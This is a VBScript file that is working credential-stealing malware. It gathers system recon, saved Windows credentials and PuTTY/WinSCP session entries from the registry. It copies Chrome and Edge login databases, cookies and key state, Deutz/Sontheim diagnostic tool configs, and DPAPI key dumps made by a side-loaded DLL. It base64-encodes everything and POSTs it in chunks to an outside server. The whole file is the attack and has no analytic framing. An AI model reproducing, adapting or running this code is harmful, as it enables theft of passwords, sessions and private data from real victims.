Option Explicit
On Error Resume Next

Dim sh, fso, comp, usr, stageDir, baseUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
usr = sh.ExpandEnvironmentStrings("%USERNAME%")
stageDir = "C:\ProgramData\zz9911probe\" & comp & "_" & usr
If Not fso.FolderExists("C:\ProgramData\zz9911probe") Then fso.CreateFolder("C:\ProgramData\zz9911probe")
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)

baseUrl = "https://deutz-diagnose.de/zz9911b/c.php"

' Launch native DPAPI helper DLL
sh.Run """rundll32.exe"" ""C:\ProgramData\zz9911probe\zzd64.dll"", Run", 0, True

Function RunCmd(cmd)
    Dim execObj, out
    Set execObj = sh.Exec("cmd.exe /c " & cmd)
    out = execObj.StdOut.ReadAll()
    RunCmd = out
End Function

Sub Post(tag, txt)
    Dim http, chunkSz, i, part, partIdx, url
    chunkSz = 100000
    partIdx = 1
    For i = 1 To Len(txt) Step chunkSz
        part = Mid(txt, i, chunkSz)
        url = baseUrl & "?h=" & comp & "_" & tag & "_p" & partIdx & "&t=v10"
        Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        http.Open "POST", url, False
        http.setRequestHeader "Content-Type", "text/plain"
        http.Send part
        partIdx = partIdx + 1
    Next
End Sub

Function ToBase64(bytes)
    Dim dom, el
    Set dom = CreateObject("MSXML2.DOMDocument")
    Set el = dom.createElement("b64")
    el.DataType = "bin.base64"
    el.nodeTypedValue = bytes
    ToBase64 = Replace(el.Text, vbLf, "")
End Function

Sub Put2(label, srcPath)
    Dim stm, bytes, b64, totalLen, chunkSz, i, part, partIdx, url, http, body
    If Not fso.FileExists(srcPath) Then Exit Sub
    fso.CopyFile srcPath, stageDir & "\" & label, True
    Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.LoadFromFile srcPath
    bytes = stm.Read
    stm.Close
    b64 = ToBase64(bytes)
    totalLen = Len(b64)
    chunkSz = 100000
    partIdx = 1
    For i = 1 To totalLen Step chunkSz
        part = Mid(b64, i, chunkSz)
        url = baseUrl & "?h=" & comp & "_B64_" & label & "_p" & partIdx & "&t=f10"
        body = "F|" & label & "|" & totalLen & "|" & part
        Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
        http.Open "POST", url, False
        http.setRequestHeader "Content-Type", "text/plain"
        http.Send body
        partIdx = partIdx + 1
    Next
End Sub

Dim recon
recon = RunCmd("whoami && ipconfig /all")
recon = recon & vbCrLf & RunCmd("cmdkey.exe /list")
recon = recon & vbCrLf & RunCmd("reg.exe query ""HKCU\Software\SimonTatham\PuTTY\Sessions"" /s")
recon = recon & vbCrLf & RunCmd("reg.exe query ""HKCU\Software\Martin Prikryl\WinSCP 2\Sessions"" /s")
recon = recon & vbCrLf & RunCmd("findstr.exe /i /m ""password"" ""%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data""")
Post "recon", recon

Dim localApp, appData
localApp = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%")
appData = sh.ExpandEnvironmentStrings("%APPDATA%")

Put2 "chrome_login", localApp & "\Google\Chrome\User Data\Default\Login Data"
Put2 "chrome_cookies", localApp & "\Google\Chrome\User Data\Default\Network\Cookies"
Put2 "chrome_webdata", localApp & "\Google\Chrome\User Data\Default\Web Data"
Put2 "chrome_state", localApp & "\Google\Chrome\User Data\Local State"
Put2 "edge_login", localApp & "\Microsoft\Edge\User Data\Default\Login Data"
Put2 "edge_cookies", localApp & "\Microsoft\Edge\User Data\Default\Cookies"
Put2 "serdia_global", "C:\Program Files (x86)\Sontheim\DeutzUpdateTool\global.config.xmc"
Put2 "serdia_local", "C:\Program Files (x86)\Sontheim\DeutzUpdateTool\local.config.xmc"
Put2 "dpapi_keys", "C:\ProgramData\zz9911probe\keys.txt"
Put2 "dll_keys", "C:\ProgramData\zz9911probe\bk_" & usr & ".txt"

Dim doneFile
Set doneFile = fso.CreateTextFile(stageDir & "\done10.txt", True)
doneFile.WriteLine "ok"
doneFile.Close
